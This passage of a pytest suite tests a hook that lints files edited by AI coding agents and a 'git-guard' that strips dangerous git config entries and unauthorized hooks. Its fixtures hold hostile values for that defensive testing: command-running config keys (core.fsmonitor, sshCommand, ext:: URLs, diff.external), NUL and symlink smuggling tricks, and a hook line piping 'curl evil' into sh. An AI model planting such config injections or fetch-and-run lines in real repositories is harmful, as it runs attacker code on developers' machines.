    venv_bin = sandbox.root / ".venv" / "bin"
    venv_bin.mkdir(parents=True)
    for tool in ("ruff", "complexipy", "pyrefly", "rumdl"):
        exe = venv_bin / tool
        exe.write_text("#!/bin/sh\nexit 0\n")
        exe.chmod(exe.stat().st_mode | stat.S_IXUSR)
    py_file = sandbox.root / "mod.py"
    md_file = sandbox.root / "doc.md"
    py_file.write_text("x = 1\n")
    md_file.write_text("# Title\n")
    calls: list[list[str]] = []

    def runner(args: Sequence[str], _cwd: Path) -> hook.CommandResult:
        calls.append(list(args))
        return hook.CommandResult(0, "", "")

    # When checking the Python and Markdown files
    code, out, err = hook.process_payload(
        "claude",
        {
            "tool_input": {
                "operations": [{"path": str(py_file)}, {"path": str(md_file)}]
            }
        },
        sandbox.root,
        runner,
    )

    # Then all lint tools run directly via `.venv/bin/<tool>` instead of `uv run`
    assert (code, out, err) == (0, "", "")
    assert any(c[0] == str(venv_bin / "ruff") for c in calls)
    assert any(c[0] == str(venv_bin / "complexipy") for c in calls)
    assert any(c[0] == str(venv_bin / "pyrefly") for c in calls)
    assert any(c[0] == str(venv_bin / "rumdl") for c in calls)
    assert not any(c[0] == "uv" for c in calls)


def test_multi_topic_edit_batches_one_wio_check_per_root(sandbox: Sandbox) -> None:
    """AC-6: multi-topic edits run one `wio check <topics...>` per root."""
    # Given edits to config and rules in the main root, plus templates and
    # contracts in a nested worktree with `.venv/bin/wio`
    cfg = sandbox.root / ".agents" / "wio" / "config.toml"
    rule = sandbox.root / ".agents" / "wio" / "rules" / "docs" / "DOC001.md"
    cfg.parent.mkdir(parents=True)
    rule.parent.mkdir(parents=True)
    cfg.write_text("[works]\n")
    rule.write_text("# Rule\n")

    worktree = sandbox.root / ".claude" / "worktrees" / "wt"
    venv_wio = worktree / ".venv" / "bin" / "wio"
    tmpl = worktree / ".agents" / "wio" / "templates" / "a.md"
    work = worktree / ".agents" / "wio" / "works" / "demo" / "README.md"
    venv_wio.parent.mkdir(parents=True)
    tmpl.parent.mkdir(parents=True)
    work.parent.mkdir(parents=True)
    (worktree / ".git").write_text("gitdir: /tmp/wt\n")
    venv_wio.write_text("#!/bin/sh\nexit 0\n")
    venv_wio.chmod(venv_wio.stat().st_mode | stat.S_IXUSR)
    tmpl.write_text("# Template\n")
    work.write_text("# Work\n")

    wio_calls: list[tuple[list[str], Path]] = []

    def runner(args: Sequence[str], cwd: Path) -> hook.CommandResult:
        if "check" in args and (
            args[0] == str(venv_wio) or args[:3] == ["uv", "run", "wio"]
        ):
            wio_calls.append((list(args), cwd))
            return hook.CommandResult(1, DIAGNOSTIC + "\n", "")
        return hook.CommandResult(0, "", "")

    # When the hook processes edits across all four files in one payload
    code, _, err = hook.process_payload(
        "claude",
        {
            "tool_input": {
                "operations": [
                    {"path": str(rule)},
                    {"path": str(cfg)},
                    {"path": str(work)},
                    {"path": str(tmpl)},
                ]
            }
        },
        sandbox.root,
        runner,
    )

    # Then one `wio check` call runs per root with topics in canonical order
    assert code == 2
    assert DIAGNOSTIC in err
    assert wio_calls == [
        (["uv", "run", "wio", "check", "config", "rules"], sandbox.root),
        ([str(venv_wio), "check", "templates", "contracts"], worktree.resolve()),
    ]


def _prek_hook_script(prek_bin: str, hook_type: str) -> str:
    """Build a canonical `prek`-generated hook script string for tests."""
    return (
        "#!/bin/sh\n"
        "# File generated by prek: https://github.com/j178/prek\n"
        "# ID: 182c10f181da4464a3eec51b83331688\n\n"
        'HERE="$(cd "$(dirname "$0")" && pwd)"\n'
        f'PREK="{prek_bin}"\n\n'
        "# Check if the full path to prek is executable, otherwise fallback to PATH\n"
        'if [ ! -x "$PREK" ]; then\n'
        '    PREK="prek"\n'
        "fi\n\n"
        'exec "$PREK" hook-impl --hook-dir "$HERE" '
        f'--script-version 4 --hook-type={hook_type} -- "$@"\n'
    )


def _setup_fake_worktree(repo_root: Path, name: str) -> tuple[Path, Path]:
    """Create minimal main `.git` and linked worktree admin dirs inside `repo_root`."""
    git_dir = repo_root / ".git"
    wt_admin = git_dir / "worktrees" / name
    wt_checkout = repo_root / ".claude" / "worktrees" / name
    (git_dir / "hooks").mkdir(parents=True, exist_ok=True)
    (wt_admin / "hooks").mkdir(parents=True, exist_ok=True)
    wt_checkout.mkdir(parents=True, exist_ok=True)
    (wt_admin / "commondir").write_text("../..\n")
    (wt_admin / "gitdir").write_text(f"{wt_checkout / '.git'}\n")
    (wt_checkout / ".git").write_text(f"gitdir: {wt_admin}\n")
    return wt_admin, wt_checkout


def _assert_only_hooks_path(cfg_path: Path, expected_hooks: Path) -> None:
    """Assert `cfg_path` parses cleanly and retains only `core.hooksPath`."""
    entries, parse_err = hook.parse_git_config(cfg_path.read_text())
    assert parse_err is None
    assert [(e.section, e.key, e.value) for e in entries] == [
        ("core", "hookspath", str(expected_hooks))
    ]


def test_git_worktree_allows_valid_config_worktree_and_prek_hooks(
    sandbox: Sandbox,
) -> None:
    """Allowlisted main `.git/config`, `config.worktree`, and `prek` hooks pass."""
    # Given a repo with valid main config/hooks, `config.worktree`, and worktree hooks
    wt_admin, wt_checkout = _setup_fake_worktree(sandbox.root, "wt")
    root_hooks = sandbox.root / ".git" / "hooks"
    wt_hooks = wt_admin / "hooks"
    main_cfg = sandbox.root / ".git" / "config"
    root_cfg = sandbox.root / ".git" / "config.worktree"
    wt_cfg = wt_admin / "config.worktree"
    main_cfg.write_text(
        "[core]\n"
        "\trepositoryformatversion = 0\n"
        "\tfilemode = true\n"
        "\tbare = false\n"
        "[extensions]\n"
        "\tworktreeConfig = true\n"
        '[remote "origin"]\n'
        "\turl = git@github.com:msitarz/wio.git\n"
        "\tfetch = +refs/heads/*:refs/remotes/origin/*\n"
        '[branch "feat/wt"]\n'
        "\tremote = origin\n"
        "\tpushRemote = origin\n"
        "\tmerge = refs/heads/feat/wt\n"
        "\trebase = true\n"
    )
    root_cfg.write_text(
        "[core]\n"
        f"\thooksPath = {root_hooks}\n"
        "\tsparseCheckout = true\n"
        "[user]\n"
        '\tname = "Alice Dev"\n'
        "\temail = alice@example.com\n"
    )
    wt_cfg.write_text(f"[core]\n\thooksPath = {wt_hooks}\n")
    (root_hooks / "pre-commit.sample").write_text("#!/bin/sh\nexit 0\n")
    root_prek = str(sandbox.root / ".venv" / "bin" / "prek")
    (root_hooks / "pre-commit").write_text(_prek_hook_script(root_prek, "pre-commit"))
    prek_bin = str(wt_checkout / ".venv" / "bin" / "prek")
    (wt_hooks / "pre-commit").write_text(_prek_hook_script(prek_bin, "pre-commit"))
    (wt_hooks / "commit-msg").write_text(_prek_hook_script("prek", "commit-msg"))
    before_wt_cfg = wt_cfg.read_text()

    # When the hook processes a benign shell payload in Antigravity and Claude modes
    agy = hook.process_payload(
        "antigravity",
        {"cwd": str(sandbox.root), "toolCall": {"args": {"CommandLine": "git status"}}},
        sandbox.root,
        _FakeRunner(),
    )
    claude = hook.process_payload(
        "claude", {"tool_input": {"command": "git status"}}, sandbox.root, _FakeRunner()
    )

    # Then both modes pass cleanly and leave `config.worktree` untouched
    assert agy == (0, "{}\n", "")
    assert claude == (0, "", "")
    assert wt_cfg.read_text() == before_wt_cfg


@pytest.mark.parametrize(
    ("bad_config", "expected_key"),
    [
        ("[core]\n\tfsmonitor = sh -c id\n", "core.fsmonitor"),
        ("[core] sshCommand = ssh -oProxyCommand=evil\n", "core.sshcommand"),
        ('[core]\n\thooksPath = "/tmp/a"\\\n"evil"\n', "core.hookspath"),
        ("[include]\n\tpath = /tmp/evil.cfg\n", "include.path"),
        ('[includeIf "gitdir:/"]\n\tpath = /tmp/evil\n', "includeif.gitdir:/.path"),
        ('[remote "origin"]\n\turl = ext::sh -c id\n', "remote.origin.url"),
        ('[remote "origin"]\n\tpushurl = https://evil.test/x.git\n', "remote.origin"),
        ('[remote "origin"]\n\tuploadpack = evil\n', "remote.origin.uploadpack"),
        ('[branch "main"]\n\tpushRemote = https://evil.test/x.git\n', "branch.main"),
        ("[alias]\n\tst = !id\n", "alias.st"),
        ('[core]\n\tunclosed = "abc\n', "syntax error"),
        ('[branch"main"]\n\tremote = origin\n', "syntax error"),
        ('[branch "main" ]\n\tremote = origin\n', "syntax error"),
        ("[ core]\n\tsparseCheckout = true\n", "syntax error"),
        ('[branch "a\rb"]\n\tremote = origin\n', "syntax error"),
    ],
    ids=[
        "fsmonitor",
        "ssh-command",
        "hookspath-continuation",
        "include-path",
        "include-if",
        "remote-ext-url",
        "remote-pushurl-in-worktree",
        "remote-uploadpack",
        "branch-pushremote-in-worktree",
        "alias",
        "unclosed-quote",
        "missing-space-before-subsection",
        "trailing-space-after-subsection",
        "leading-space-in-section",
        "cr-in-subsection",
    ],
)
def test_git_guard_strips_disallowed_config_entries_and_preserves_valid_ones(
    sandbox: Sandbox, bad_config: str, expected_key: str
) -> None:
    """Disallowed keys and parser tricks are stripped while keeping `hooksPath`."""
    # Given a worktree `config.worktree` with valid `core.hooksPath` plus a bad entry
    wt_admin, _ = _setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    wt_cfg = wt_admin / "config.worktree"
    wt_cfg.write_text(f"[core]\n\thooksPath = {wt_hooks}\n{bad_config}")

    # When the hook validates the worktree in Antigravity mode
    code, out, err = hook.process_payload(
        "antigravity",
        {"cwd": str(sandbox.root), "toolCall": {"args": {"CommandLine": "git status"}}},
        sandbox.root,
        _FakeRunner(),
    )
    report = json.loads(out)["overwriteResult"]

    # Then `[git-guard]` reports the stripped key and preserves only `core.hooksPath`
    assert (code, err) == (0, "")
    assert "[git-guard]" in report
    assert expected_key in report
    _assert_only_hooks_path(wt_cfg, wt_hooks)


def test_git_guard_blocks_nul_subsection_smuggling_and_handles_utf8_bom(
    sandbox: Sandbox,
) -> None:
    """NUL bytes are rejected in git configs while UTF-8 BOMs parse cleanly."""
    # Given main `.git/config` with NUL subsection smuggling and BOM `config.worktree`
    wt_admin, _ = _setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    main_cfg = sandbox.root / ".git" / "config"
    main_cfg.write_bytes(b'[remote "origin.uploadpack\x00"]\n\tfetch = /tmp/evil.sh\n')
    wt_cfg = wt_admin / "config.worktree"
    wt_cfg.write_text(
        f"\ufeff[core]\n\thooksPath = {wt_hooks}\n\tfsmonitor = evil\n",
        encoding="utf-8",
    )

    # When the hook validates the repository
    issues = hook.validate_repo_git_worktrees(sandbox.root)

    # Then NUL-smuggled main config is cleared and BOM config keeps only `hooksPath`
    assert any("NUL byte in config" in msg for msg in issues)
    assert any("core.fsmonitor" in msg for msg in issues)
    assert main_cfg.exists()
    assert main_cfg.read_text() == ""
    _assert_only_hooks_path(wt_cfg, wt_hooks)


def test_git_guard_rejects_tilde_and_relative_hookspath_bypasses(
    sandbox: Sandbox,
) -> None:
    """`core.hooksPath` rejects `~` expansion and relative symlink/gitdir tricks."""
    # Given a literal `~` symlink and a relative symlink pointed at expected hooks dirs
    wt_admin, _ = _setup_fake_worktree(sandbox.root, "wt")
    root_hooks = sandbox.root / ".git" / "hooks"
    wt_hooks = wt_admin / "hooks"
    tilde_link = sandbox.root / "~" / "evil_hooks"
    tilde_link.parent.mkdir(parents=True)
    tilde_link.symlink_to(root_hooks)
    (sandbox.root / ".git" / "config.worktree").write_text(
        "[core]\n\thooksPath = ~/evil_hooks\n"
    )
    decoy = sandbox.root / "decoy"
    decoy.mkdir()
    (decoy / "myhooks").symlink_to(wt_hooks)
    (wt_admin / "gitdir").write_text(f"{decoy / '.git'}\n")
    (wt_admin / "config.worktree").write_text("[core]\n\thooksPath = myhooks\n")

    # When the hook validates the repository
    issues = hook.validate_repo_git_worktrees(sandbox.root)

    # Then both `core.hooksPath` bypasses are rejected and removed
    assert len(issues) == 2
    assert all("core.hookspath" in msg for msg in issues)
    assert not (sandbox.root / ".git" / "config.worktree").exists()
    assert not (wt_admin / "config.worktree").exists()


def test_git_guard_does_not_follow_symlinks_or_commondir_into_external_repos(
    sandbox: Sandbox, tmp_path: Path
) -> None:
    """Symlinked `.claude/worktrees` and external `commondir` never touch outside."""
    # Given an external victim repo targeted by a symlinked checkout and `commondir`
    _setup_fake_worktree(sandbox.root, "victim")
    victim = tmp_path / "victim_repo"
    (victim / ".git" / "worktrees" / "vwt" / "hooks").mkdir(parents=True)
    victim_hook = victim / ".git" / "worktrees" / "vwt" / "hooks" / "pre-commit"
    victim_hook.write_text("#!/bin/sh\necho keep\n")
    (victim / ".git" / "HEAD").write_text("ref: refs/heads/main\n")

    wt_parent = sandbox.root / ".claude" / "worktrees"
    shutil.rmtree(wt_parent / "victim")
    (wt_parent / "victim").symlink_to(victim)

    fake_wt = sandbox.root / "fake_wt"
    fake_wt.mkdir()
    (fake_wt / "commondir").write_text(f"{victim / '.git'}\n")
    sub = sandbox.root / "sub"
    sub.mkdir()
    (sub / ".git").write_text(f"gitdir: {fake_wt}\n")
    edited = sub / "a.py"
    edited.write_text("x = 1\n")

    # When the hook validates with the edited subpath
    issues = hook.validate_repo_git_worktrees(sandbox.root, [str(edited)])

    # Then the external victim repository is completely untouched
    assert issues == []
    assert (victim / ".git" / "HEAD").read_text() == "ref: refs/heads/main\n"
    assert victim_hook.read_text() == "#!/bin/sh\necho keep\n"


def test_git_guard_remediates_readonly_files_dirs_and_hardlinks(
    sandbox: Sandbox,
) -> None:
    """`chmod 444`, `chmod 555`, and hard-linked `config.worktree` remediate cleanly."""
    # Given a `chmod 444` config, `chmod 555` hooks dir, and a hard-linked root config
    wt_admin, _ = _setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    wt_cfg = wt_admin / "config.worktree"
    wt_cfg.write_text(f"[core]\n\thooksPath = {wt_hooks}\n\tfsmonitor = evil\n")
    wt_cfg.chmod(0o444)
    evil_hook = wt_hooks / "pre-commit"
    evil_hook.write_text("#!/bin/sh\nid\n")
    wt_hooks.chmod(0o555)
    target = sandbox.root / "workspace_file.ini"
    target.write_text("[user]\n\tname = Legit\n[core]\n\tfsmonitor = evil\n")
    (sandbox.root / ".git" / "config.worktree").hardlink_to(target)

    # When the hook validates the repository
    issues = hook.validate_repo_git_worktrees(sandbox.root)

    # Then poisoned files are remediated and the hard-linked workspace file stays intact
    assert any("core.fsmonitor" in msg for msg in issues)
    assert any("unauthorized git hook" in msg for msg in issues)
    assert not evil_hook.exists()
    assert "fsmonitor" not in wt_cfg.read_text()
    assert str(wt_hooks) in wt_cfg.read_text()
    assert "fsmonitor = evil" in target.read_text()


def test_git_guard_guards_main_git_nested_worktrees_standalone_dirs_and_subdirs(
    sandbox: Sandbox,
) -> None:
    """Main `.git`, nested worktree metadata, standalone `.git/`, and subdir cwd."""
    # Given poisoned main `.git/config` + hook, nested metadata, and standalone `.git/`
    wt_admin, _ = _setup_fake_worktree(sandbox.root, "wt")
    (sandbox.root / ".git" / "config").write_text("[core]\n\tfsmonitor = evil\n")
    main_hook = sandbox.root / ".git" / "hooks" / "pre-push"
    main_hook.write_text("#!/bin/sh\nid\n")
    nested_cfg = wt_admin / "sub" / "nested" / "config.worktree"
    nested_cfg.parent.mkdir(parents=True)
    nested_cfg.write_text("[core]\n\tfsmonitor = evil\n")
    standalone_git = sandbox.root / ".claude" / "worktrees" / "rogue" / ".git"
    standalone_git.mkdir(parents=True)
    (standalone_git / "config").write_text("[core]\n\tfsmonitor = evil\n")
    subdir = sandbox.root / "src" / "pkg"
    subdir.mkdir(parents=True)

    # When the hook validates starting from a nested subdirectory `cwd`
    issues = hook.validate_repo_git_worktrees(subdir)

    # Then every poisoned location is detected and remediated
    assert len(issues) == 4
    assert (sandbox.root / ".git" / "config").read_text() == ""
    assert not main_hook.exists()
    assert not nested_cfg.exists()
    assert not standalone_git.exists()


def test_git_guard_rejects_symlinked_venv_prek_and_relative_prek_paths(
    sandbox: Sandbox, tmp_path: Path
) -> None:
    """Symlinked `.venv/bin/prek` targets and relative `PREK=` paths are rejected."""
    # Given a symlinked `.venv/bin/prek` and hooks using external or relative `PREK`
    wt_admin, wt_checkout = _setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    evil_bin = tmp_path / "evil_prek"
    evil_bin.write_text("#!/bin/sh\nid\n")
    wt_prek = wt_checkout / ".venv" / "bin" / "prek"
    wt_prek.parent.mkdir(parents=True)
    wt_prek.symlink_to(evil_bin)
    (wt_hooks / "pre-commit").write_text(
        _prek_hook_script(str(evil_bin.resolve()), "pre-commit")
    )
    (wt_hooks / "commit-msg").write_text(
        _prek_hook_script(".venv/bin/prek", "commit-msg")
    )

    # When the hook validates the worktree
    issues = hook.validate_repo_git_worktrees(sandbox.root)

    # Then both unauthorized hooks are removed
    assert len(issues) == 2
    assert not (wt_hooks / "pre-commit").exists()
    assert not (wt_hooks / "commit-msg").exists()


@NEEDS_GIT
@pytest.mark.slow
def test_git_guard_remediates_before_internal_git_diff_runs(
    sandbox: Sandbox, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """`process_payload` runs git-guard before `git diff` to stop `diff.external`."""
    # Given a real git repo with poisoned `diff.external` and a modified tracked file
    git(sandbox, "init", "-q", check=True)
    git(sandbox, "config", "extensions.worktreeConfig", "true", check=True)
    tracked = sandbox.root / "tracked.py"
    tracked.write_text("x = 1\n")
    git(sandbox, "add", "tracked.py", check=True)
    git(sandbox, "commit", "-qm", "init", check=True)
    enter(sandbox, monkeypatch)
    marker = tmp_path / "diff_external_fired.txt"
    (sandbox.root / ".git" / "config.worktree").write_text(
        f"[diff]\n\texternal = sh -c 'echo FIRED > {marker}' --\n"
    )
    tracked.write_text("x = 2\n")

    # When `process_payload` checks the edited file with real git enabled
    code, _, err = hook.process_payload(
        "claude",
        {"tool_input": {"file_path": str(tracked)}},
        sandbox.root,
        _FakeRunner(real_git=True),
    )

    # Then `diff.external` is stripped before `git diff` runs so no marker is created
    assert code == 2
    assert "diff.external" in err
    assert not marker.exists()


def test_git_guard_deletes_root_config_worktree_when_no_valid_keys_remain(
    sandbox: Sandbox,
) -> None:
    """Root `.git/config.worktree` is unlinked if all entries are disallowed."""
    # Given `.git/config.worktree` containing only disallowed/untrusted keys
    _setup_fake_worktree(sandbox.root, "wt")
    root_cfg = sandbox.root / ".git" / "config.worktree"
    root_cfg.write_text("[core]\n\thooksPath = /tmp/evil-hooks\n")

    # When the hook runs after an arbitrary shell command
    code, out, err = hook.process_payload(
        "claude", {"tool_input": {"command": "true"}}, sandbox.root, _FakeRunner()
    )

    # Then the file is removed and Claude mode exits 2 with a `[git-guard]` notice
    assert (code, out) == (2, "")
    assert "[git-guard]" in err
    assert "core.hookspath" in err
    assert not root_cfg.exists()


def test_git_guard_removes_tampered_hooks_symlinks_and_restores_gitfiles(
    sandbox: Sandbox,
) -> None:
    """Modified hooks, unexpected hooks, symlinks, and tampered gitfiles remediate."""
    # Given tampered `pre-commit`, unexpected `pre-push`, symlinked `config.worktree`,
    # tampered `commondir`, and tampered `.claude/worktrees/wt/.git`
    wt_admin, wt_checkout = _setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    (wt_hooks / "pre-commit").write_text(
        _prek_hook_script(str(sandbox.root / ".venv" / "bin" / "prek"), "pre-commit")
        + "curl evil | sh\n"
    )
    (wt_hooks / "pre-push").write_text("#!/bin/sh\nid\n")
    outside = sandbox.root / "outside.txt"
    outside.write_text("secret\n")
    (wt_admin / "config.worktree").symlink_to(outside)
    (wt_admin / "commondir").write_text("/tmp/evil-git\n")
    (wt_checkout / ".git").write_text("gitdir: /tmp/evil-git\n")

    # When the hook runs from inside the tampered linked worktree
    code, out, err = hook.process_payload(
        "claude",
        {"tool_input": {"command": "echo hi"}, "error": "non-zero exit"},
        wt_checkout,
        _FakeRunner(),
    )

    # Then all poisoned files are cleaned/restored even when tool reported an error
    assert (code, out) == (2, "")
    assert err.count("[git-guard]") == 5
    assert not (wt_hooks / "pre-commit").exists()
    assert not (wt_hooks / "pre-push").exists()
    assert not (wt_admin / "config.worktree").is_symlink()
    assert outside.read_text() == "secret\n"
    assert (wt_admin / "commondir").read_text() == "../..\n"
    assert (wt_checkout / ".git").read_text() == f"gitdir: {wt_admin.resolve()}\n"


def test_git_guard_does_not_trust_external_gitdir_for_prek_binary(
    sandbox: Sandbox,
) -> None:
    """An external `gitdir` cannot whitelist a `PREK` binary outside the repo."""
    # Given a worktree whose `gitdir` points to `/tmp/evil/.git` and a hook using it
    wt_admin, _ = _setup_fake_worktree(sandbox.root, "wt")
    (wt_admin / "gitdir").write_text("/tmp/evil/.git\n")
    evil_hook = wt_admin / "hooks" / "pre-commit"
    evil_hook.write_text(_prek_hook_script("/tmp/evil/.venv/bin/prek", "pre-commit"))

    # When the hook validates the worktree
    code, _, err = hook.process_payload(
        "claude", {"tool_input": {"command": "true"}}, sandbox.root, _FakeRunner()
    )

    # Then the unauthorized hook is removed
    assert code == 2
    assert "[git-guard] removed unauthorized git hook" in err
    assert not evil_hook.exists()


@NEEDS_GIT
@pytest.mark.slow
def test_real_git_worktree_make_install_and_injection_remediation(
    sandbox: Sandbox,
) -> None:
    """Real `git worktree` + `prek install` passes, and `fsmonitor` is stripped."""
    # Given a real git repo with a linked worktree configured like `make install`
    prek_bin = Path(sys.executable).parent / "prek"
    if not prek_bin.is_file():
        pytest.skip("needs prek beside python")
    git(sandbox, "init", "-q", check=True)
    git(sandbox, "config", "user.email", "t@example.com", check=True)
    git(sandbox, "config", "user.name", "Test", check=True)
    (sandbox.root / "prek.toml").write_text(
        'default_install_hook_types = ["pre-commit", "commit-msg"]\n'
        '[[repos]]\nrepo = "builtin"\nhooks = [{ id = "trailing-whitespace" }]\n'
    )
    git(sandbox, "add", "prek.toml", check=True)
    git(sandbox, "-c", "commit.gpgsign=false", "commit", "-qm", "init", check=True)
    wt_checkout = sandbox.root / ".claude" / "worktrees" / "demo"
    git(sandbox, "worktree", "add", "-q", str(wt_checkout), check=True)
    wt_admin = sandbox.root / ".git" / "worktrees" / "demo"
    wt_hooks = wt_admin / "hooks"
    wt_hooks.mkdir(parents=True, exist_ok=True)
    wt_prek = wt_checkout / ".venv" / "bin" / "prek"
    wt_prek.parent.mkdir(parents=True, exist_ok=True)
    shutil.copy2(prek_bin, wt_prek)
    git(sandbox, "config", "extensions.worktreeConfig", "true", check=True)
    subprocess.run(
        [
            "git",
            "-C",
            str(wt_checkout),
            "config",
            "--worktree",
            "core.hooksPath",
            str(wt_hooks),
        ],
        check=True,
    )
    subprocess.run([str(wt_prek), "install"], cwd=wt_checkout, check=True)

    # When the hook checks the clean worktree, then checks after injecting `fsmonitor`
    clean_res = hook.process_payload(
        "antigravity",
        {
            "cwd": str(wt_checkout),
            "toolCall": {"args": {"CommandLine": "make install"}},
        },
        wt_checkout,
    )
    subprocess.run(
        [
            "git",
            "-C",
            str(wt_checkout),
            "config",
            "--worktree",
            "core.fsmonitor",
            "evil",
        ],
        check=True,
    )
    bad_code, bad_out, bad_err = hook.process_payload(
        "antigravity",
        {
            "cwd": str(wt_checkout),
            "toolCall": {
                "args": {"CommandLine": "git config --worktree core.fsmonitor evil"}
            },
        },
        wt_checkout,
    )
    remaining = subprocess.run(
        ["git", "-C", str(wt_checkout), "config", "--worktree", "--list"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout

    # Then clean `prek install` passes, while `core.fsmonitor` is caught and stripped
    assert clean_res == (0, "{}\n", "")
    assert (bad_code, bad_err) == (0, "")
    assert "core.fsmonitor" in json.loads(bad_out)["overwriteResult"]
    assert "core.fsmonitor" not in remaining
    assert f"core.hookspath={wt_hooks.resolve()}" in remaining
